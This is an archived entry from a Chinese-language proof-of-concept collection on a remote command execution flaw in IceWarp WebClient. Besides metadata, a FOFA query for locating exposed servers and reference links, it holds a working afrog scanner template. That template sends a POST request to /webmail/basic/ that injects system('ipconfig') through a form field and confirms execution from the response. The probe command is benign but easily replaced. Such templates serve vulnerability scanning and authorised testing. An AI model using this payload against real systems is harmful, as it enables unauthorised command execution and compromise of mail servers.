---
title: 'icewarp-webclient-basic-rce: IceWarp WebClient basic 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: icewarp
product: IceWarp WebClient
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/icewarp-webclient-basic-rce.yaml
biupoc_url: https://poc.biu.life/ti/k55FANhFRgpms7Udc7GZ574EjtB3xi84mWTWWIfeCNbNjrqxSbaf0o--HCsZ9ZhiCphIuHo7uGivAdbGxBIYlz7LajxS0rhiYUehbYzFCTsx_PyEFeYHvH57p_dUvIFP
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/IceWarp-WebClient-basic-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_67810151/article/details/138439440
- https://github.com/FDlucifer/firece-fish/blob/main/pocs/vb_2021_0022_IceWarp_WebClient_Basic_RCE.py
- https://www.saury.net/2217.html
- https://github.com/H4K6/Goby-POC/blob/main/IceWarp_WebClient_basic_RCE.json
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/icewarp-webclient-rce.yaml
- https://s4e.io/tools/icewarp-webclient-remote-code-execution
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/IceWarp/IceWarp%20WebClient%20basic%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
---

# icewarp-webclient-basic-rce: IceWarp WebClient basic 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/k55FANhFRgpms7Udc7GZ574EjtB3xi84mWTWWIfeCNbNjrqxSbaf0o--HCsZ9ZhiCphIuHo7uGivAdbGxBIYlz7LajxS0rhiYUehbYzFCTsx_PyEFeYHvH57p_dUvIFP) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：IceWarp WebClient
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

IceWarp WebClient 存在远程命令执行漏洞，攻击者构造特殊的请求即可远程命令执行fofa: app="IceWarp-公司产品"

## PoC

```yaml
id: icewarp-webclient-basic-rce

info:
  name: IceWarp WebClient basic 远程命令执行漏洞
  author: daffainfo
  severity: critical
  verified: true
  description: |-
    IceWarp WebClient 存在远程命令执行漏洞，攻击者构造特殊的请求即可远程命令执行
    fofa: app="IceWarp-公司产品"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/IceWarp%20WebClient%20basic%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
  tags: icewarp,webclient,basic,rce
  created: 2025/08/20

rules:
  r0:
    request:
      method: POST
      path: /webmail/basic/
      headers:
        Cookie: use_cookies=1
      body: |
        _dlg[captcha][target]=system(\'ipconfig\')\
    expression: response.status == 302  && response.body.bcontains(b'Windows IP')
expression: r0()
```

独立文件：[`pocs/2025/2025_icewarp-webclient-basic-rce-icewarp-webclient-basic-远程命令执行漏洞.yaml`](../../pocs/2025/2025_icewarp-webclient-basic-rce-icewarp-webclient-basic-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/icewarp-webclient-basic-rce.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/IceWarp-WebClient-basic-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_67810151/article/details/138439440
- https://github.com/FDlucifer/firece-fish/blob/main/pocs/vb_2021_0022_IceWarp_WebClient_Basic_RCE.py
- https://www.saury.net/2217.html
- https://github.com/H4K6/Goby-POC/blob/main/IceWarp_WebClient_basic_RCE.json
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/icewarp-webclient-rce.yaml
- https://s4e.io/tools/icewarp-webclient-remote-code-execution
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/IceWarp/IceWarp%20WebClient%20basic%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
